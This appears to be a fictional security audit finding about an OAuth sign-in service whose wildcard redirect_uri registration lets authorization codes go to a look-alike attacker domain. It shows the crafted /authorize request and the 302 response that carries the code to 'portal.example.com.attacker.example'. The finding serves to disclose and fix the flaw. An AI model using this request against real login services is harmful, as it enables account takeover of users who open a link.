---
finding: OAFS-0077
finding_revision: 1
fictional: true
groups:
  - name: Company sign-in service
    risk: high
    rationale: >-
      An attacker could obtain access to the account of any user who opened a link. The
      client was a browser application that did not use PKCE.
    modifiers:
      - id: response-can-be-used-directly
    arrangement: single
    items:
      - type: http-endpoint
        values: {method: GET, path: /authorize, parameter: redirect_uri}
        notes: The registration of the client web-portal contained the pattern https://*.example.com*.
---

## Technical Details

The client `web-portal` had registered `https://*.example.com*`. The authorization server also accepted `https://portal.example.com.attacker.example/`:

```http
GET /authorize?response_type=code&client_id=web-portal&redirect_uri=https%3A%2F%2Fportal.example.com.attacker.example%2F&scope=openid&state=test HTTP/1.1
Host: login.example.com
Cookie: sso=[test session]
```

The server sent the authorization response to that URI:

```http
HTTP/1.1 302 Found
Location: https://portal.example.com.attacker.example/?code=[removed]&state=test
```

The code could be exchanged for an access token of the test user, because the client had no secret and did not use PKCE.
